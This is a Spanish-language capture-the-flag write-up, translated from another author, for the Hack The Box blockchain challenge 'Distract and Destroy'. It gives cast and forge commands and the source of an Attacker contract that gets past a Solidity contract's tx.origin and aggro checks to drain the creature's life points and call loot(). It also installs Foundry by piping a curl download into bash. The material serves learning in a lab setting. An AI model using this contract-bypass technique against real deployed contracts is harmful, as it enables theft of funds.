# Distract and Destroy

## Disclosure
All rights and credits go to [Hugo Bear](https://www.jasonturley.xyz/hackthebox-distract-and-destroy/), this is just a translation of his solution. For a better understanding, please check his original post. 

## Objetivo
Reducir los puntos de vida de la criatura a cero, para obtener la bandera del challenge distract and destroy the HTB.

## Herramientas
Contratos inteligentes de Foundry, desarollados en Etherum, para más información puedes consultarla directamente en el challenge.

Intalación desde bash:

```
curl -L https://foundry.paradigm.xyz | bash
source ~/.bashrc
export PATH="$PATH:/directory/.foundry/bin"
foundryup
```

## Procedimiento
1. En primer lugar recibimos dos archivos. El Setup.sol y el Creature.sol. El que más nos importará para resolver el challenge es el Creature.sol y sus funciones.

2. Revisando Creature.sol nos podemos dar cuenta que tiene la funcion de `attack(unit256 _damage)`, pero existe una condición de `tx.origin != msg.sender` en su función `_isOffBalance()` para verificar si el atacante es un contrato intermediario, y exige que `aggro != msg.sender`, es decir, necesitamos llamar a `attack` desde un contrato y no directamente desde el EOA (Externally Owned Account) para pasar esta condición.

3. Llamamos a `aggro()` para verificar que este 0 como default.

```
cast call $TARGET_ADDRESS "aggro()" --rpc-url $RPC_URL
# Result
0x0000000000000000000000000000000000000000000000000000000000000000
```

4. Llamamos `attack(unit256 _damage)` desde nuestro EOA para actualizar `aggro()` con nuestra dirección.

```
cast send $TARGET_ADDRESS "attack(uint256)" 1000 --rpc-url $RPC_URL --private-key $PRIVATE_KEY
```

5. Confirmamos que `aggro()` cambio de valor.

```
cast call $TARGET_ADDRESS "aggro()" --rpc-url $RPC_URL
```
6. Creamos nuestro contrato.

```
//SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {Creature} from "./Creature.sol";

contract Attacker {

    Creature public creature;

    constructor (Creature _creature) {
        creature = _creature;
    } 

    function exploit() public {
        uint256 damage = 1000;

        creature.attack(damage);

        creature.loot();
    }

    /// Fallback and receive methods to accept ether
    fallback() external payable {}

    receive() external payable {}
}
```

7. Subimos nuestro contrato.
```
forge create ./directory/Attacker.sol:Attacker --broadcast -r $RPC_URL --private-key $PRIVATE_KEY --constructor-args $TARGET_ADDRESS --verify
```

8. Utilizamos la dirección que sale en `deployed to` y realizamos el ataque.
```
cast send $deployed_to_address "exploit()" --rpc-url $RPC_URL --private-key $PRIVATE_KEY 
```

9. Confirmamos que sus puntos de vida cayeron a 0. 
```
cast call $TARGET_ADDRESS "lifePoints()" -r $RPC_URL 
```

10. Una vez que confirmemos que la criatura tiene 0 puntos de vida podemos entrar a `[ip]/flag`

## Descubrimientos
- La bandera fue capturada omitiendo la condición de aggro al atacar desde un contrato y un EOA.

## Conclusión
Nos muestra como pueden funcionar los contratos inteligentes y poder saltar ciertas condiciones.
